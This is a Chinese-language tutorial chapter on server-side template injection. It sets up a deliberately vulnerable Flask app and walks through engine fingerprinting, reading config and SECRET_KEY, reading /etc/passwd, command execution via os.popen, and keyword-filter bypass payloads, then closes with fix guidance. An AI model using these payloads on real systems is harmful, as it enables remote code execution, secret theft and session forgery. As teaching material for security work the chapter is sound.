模板注入
========================================

本节导学
----------------------------------------
- 学完能做到：用一次算术探测确认“我的输入被当成模板代码”，按响应差异判断引擎，再从读配置走到读文件、执行命令。
- 前置知识：Python 的对象模型与魔术方法（见 basic/web）、HTTP 参数与模板渲染的基本概念（见 framework 章）。
- 真实工作中的位置：SSTI 多见于“可自定义模板/邮件模板/通知文案/报表模板”的功能，一旦成立通常是 RCE，而且是绕过 WAF 最省事的一类。

原理
----------------------------------------
模板引擎的工作是“把模板文本和上下文数据合成输出”。模板文本里有语法（``{{ }}``、``{% %}``、``${}``），引擎会解析并执行它。危险在于：如果用户的输入被拼进了模板文本，而不是作为上下文变量传入，那么用户写的语法就会被执行。

类比：你请秘书“照这份稿子念”。如果稿子只是内容（上下文），她照字念；如果稿子里夹了“念到这里时去把保险柜打开”（模板语法），她也会照做。

因果链：
1. 业务允许用户影响模板内容：自定义邮件、自定义页面、错误的 ``render_template_string`` 用法。
2. 代码把 ``request.args`` 拼进模板字符串，而不是作为变量传入。
3. 引擎把用户输入当代码解析，表达式被求值。
4. 表达式能访问对象、模块、内置函数，于是能读文件、执行命令。

要区分两个概念：服务端模板注入（SSTI，后果最重）与客户端模板注入（CSTI，例如 AngularJS 的 ``{{ }}`` 在浏览器里求值，可导致 XSS）。判据是看表达式有没有在服务端算出来。

分类与判断
----------------------------------------
按回显分：回显型（表达式结果直接出现在响应里）、盲型（结果不回显，只能靠延时或副作用判定）。

按引擎分（先识别再打，别背错 payload）：
- Jinja2 / Twig：``{{7*7}}`` 都返回 49，用 ``{{7*'7'}}`` 区分——Jinja2 得到 ``7777777``，Twig 得到 49。
- Freemarker：``${7*7}`` 返回 49。
- Velocity：``#set($x=7*7)$x`` 返回 49。
- Smarty：``{7*7}`` 返回 49，也可试 ``{php}echo 1;{/php}``。
- Django 模板：``{{7*7}}`` 原样输出，因为它不支持算术；``{% debug %}`` 能列上下文。
- ERB（Ruby）：``<%= 7*7 %>`` 返回 49。

按可控面分：能控整段模板文本（最好）、只能控模板里的一个字段名（要试变量名注入）、只能控上下文值（一般打不动）。

前置知识速查
----------------------------------------
1. Jinja2 沙箱外的常用入口：``config``、``request``、``url_for``、``get_flashed_messages``、``lipsum``。
2. 对象链：``''.__class__`` 拿类，``.__mro__`` 拿继承链，``.__subclasses__()`` 列所有子类，``.__init__.__globals__`` 拿函数所在模块的全局变量。
3. 文件与命令：``__builtins__['open']`` 读文件，``__import__('os').popen('id').read()`` 执行命令。
4. 常见过滤与对策：过滤 ``_`` 时用 ``request.args`` 传参或 ``[attr]`` 取值；过滤 ``{{`` 时试 ``{% %}}``、``${}`` 或换编码。
5. 子类下标会随环境变化：``__subclasses__()[N]`` 里的 N 必须先列出来再挑。

环境准备
----------------------------------------
起一个最小靶子（Flask + 拼模板）：

::

    pip install flask
    # 保存为 app.py，然后 python app.py
    cat > app.py <<'EOF'
    from flask import Flask, request, render_template_string
    app = Flask(__name__)
    @app.route('/')
    def idx():
        name = request.args.get('name', 'world')
        return render_template_string('Hello ' + name)
    app.run(host='0.0.0.0', port=PORT)
    EOF

判据：访问 ``/?name={{7*7}}``，页面显示 ``Hello 49`` 就说明模板注入成立；显示 ``Hello 7*7`` 说明只是普通文本替换。

分步实操
----------------------------------------
Step 1：确认模板注入
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先确认输入被当代码求值，而不是被转义。

::

    ?name={{7*7}}
    ?name=${7*7}
    ?name=<%= 7*7 %>
    ?name={7*7}

应看到：对应引擎返回 49；其它写法原样输出。
判读：显示 49 就说明服务端在算表达式。显示 ``49`` 但页面其余部分不变，是“只渲染这一次”的典型特征；显示未变则可能是上下文赋值，不可能注入。

Step 2：识别引擎
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用差异化的表达式区分 Jinja2、Twig 与其它引擎。

::

    ?name={{7*'7'}}      # Jinja2 -> 7777777，Twig -> 49
    ?name={{7/0}}        # 报错栈里常带引擎名与版本
    ?name={{config}}     # 只有 Jinja2 有 config 对象

应看到：返回值的类型差异，或错误页里出现 ``jinja2``、``Twig`` 字样。
判读：报错页是最快的识别途径，它还会暴露路径与框架版本，后面的 payload 要按版本挑。

Step 3：读配置与上下文
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先拿低风险信息（密钥、数据库地址），再决定是否上命令。

::

    ?name={{config}}
    ?name={{config.items()}}
    ?name={{self.__dict__}}
    ?name={{get_flashed_messages.__globals__['current_app'].config}}

应看到：一串配置项，常见 ``SECRET_KEY``、``SQLALCHEMY_DATABASE_URI``。
判读：拿到 ``SECRET_KEY`` 就可以伪造 Flask session，这往往比直接命令执行更隐蔽。

Step 4：读文件
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：通过内置函数打开文件。

::

    ?name={{request.__init__.__globals__['__builtins__'].open('/etc/passwd').read()}}
    ?name={{lipsum.__globals__['os'].popen('id').read()}}

应看到：文件内容或命令输出。
判读：``__builtins__`` 可能是 dict 也可能是 module，取不到时改成 ``['__builtins__']['open']`` 或先 ``{{request.__init__.__globals__.keys()}}`` 看有哪些键。

Step 5：执行命令
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：从对象链走到 ``os`` 模块。

::

    ?name={{url_for.__globals__['__builtins__'].__import__('os').system('id')}}
    ?name={{cycler.__init__.__globals__.os.popen('id').read()}}
    ?name={{''.__class__.__mro__[-1].__subclasses__()}}

应看到：``system`` 没有回显时用 ``popen(...).read()``；``subclasses()`` 会返回一个长列表，先在本地数出目标类的下标。
判读：不同环境下标不同，别硬编码网上的 40/59，先列再取：

::

    ?name={{''.__class__.__mro__[1].__subclasses__()[INDEX].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()}}

Step 6：绕过过滤
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：关键字被过滤时拆字符串、走参数、换取值方式。

::

    # 字符串拼接，绕 __class__ / __subclasses__ 关键字
    ?name={{request['__cl'+'ass__'].__base__.__base__.__base__['__subcla'+'sses__']()[INDEX]}}

    # 把关键字放在自己的参数里，模板里只做取值
    ?name={{''[request.args.clas][request.args.mr][1][request.args.subc]()}}&clas=__class__&mr=__mro__&subc=__subclasses__

    # 用 attr / getitem 过滤器绕点号与下划线
    ?name={{request|attr('__class__')}}
    ?name={{''['__class__']}}

应看到：与未过滤时相同的输出。
判读：``{{ }}`` 被过滤时试 ``{% print(...) %}``；引号被过滤时用 ``request.args`` 里的值代替字符串常量。

验证与判读
----------------------------------------
成功的证据链：算术表达式被求值（引擎确认）→ 能读到对象属性（上下文确认）→ 能拿到文件内容或命令输出（危害确认）。
失败时先查三件事：表达式是否真的进了模板（还是只做了字符串替换）、引擎判断是否错（换 ``${}`` 与 ``{%%}`` 试）、沙箱是否屏蔽了 ``__globals__``。

常见坑
----------------------------------------
- ``{{7*7}}`` 显示 49 但后续 payload 全空：目标开了沙箱，把 ``__globals__``、``__subclasses__`` 屏蔽了，要找沙箱逃逸点。
- 下标硬编码报 IndexError：不同 Python 版本子类顺序不同，先列后取。
- 只在邮件/PDF 里看到结果：那是异步渲染，回显在别处，别当成失败。
- 用 ``system`` 没回显：改用 ``popen(...).read()`` 或把输出写进可访问文件。
- 把 CSTI 当 SSTI：AngularJS 的 ``{{ }}`` 在浏览器算，服务端响应里看不到 49，这类问题按 XSS 处理。

练习
----------------------------------------
1. 用两种表达式确认靶子是 Jinja2 而不是 Twig，并说明差异原因。
2. 读出靶子的 ``SECRET_KEY``，再用它伪造一个 Flask session（提示：flask-unsign 的思路）。
3. 先列出 ``__subclasses__()``，找出能执行命令的类，写出完整调用链。
4. 给靶子加一条过滤：禁止出现 ``__``、``class``、``globals``。然后用参数化写法绕过。
5. 对比 SSTI 与 CSTI 的判定差异，各给一条最小验证请求。

小结
----------------------------------------
原理是“用户输入被当成模板代码”，判据是“算术表达式被求值”，动作是“探测 → 识别引擎 → 读配置 → 读文件/执行 → 绕过滤”。
修复主线：用户输入只作为上下文变量、模板目录与内容不可由用户控制、开启沙箱并做白名单。

参考链接
----------------------------------------
- `PortSwigger Server-side template injection <https://portswigger.net/web-security/server-side-template-injection>`_
- `OWASP 模板注入说明 <https://owasp.org/www-community/attacks/Server-Side_Template_Injection>`_
- `用 Python 特性在 Jinja2 模板中执行任意代码 <https://blog.knownsec.com/2016/02/use-python-features-to-execute-arbitrary-codes-in-jinja2-templates/>`_